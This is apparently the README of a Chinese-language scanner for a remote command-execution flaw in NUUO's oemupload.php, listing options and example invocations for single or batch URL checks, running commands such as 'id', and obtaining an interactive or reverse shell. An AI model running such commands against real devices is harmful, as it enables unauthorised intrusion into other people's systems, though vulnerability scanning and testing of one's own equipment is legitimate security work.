# NUUO oemupload.php 存在命令执行

参数

```
options:
  -h, --help            show this help message and exit
  -u URL, --url URL     请输入待检测的URL
  -f FILE, --file FILE  请输入一行一个URL的文件地址
  -c ..., --exec ...    请输入命令
  -s SHELL, --shell SHELL
                        输入I获取shell,输入R反弹shell
```

样例：

```
单个url检测：
python .\NUUO-RCE-Scanner.py -u url
批量检测
python .\NUUO-RCE-Scanner.py -f urls.txt
执行命令
python .\NUUO-RCE-Scanner.py -u url -c id
获取shell
python .\NUUO-RCE-Scanner.py -u url -s I
反弹shell
python .\NUUO-RCE-Scanner.py -u url -s R
```

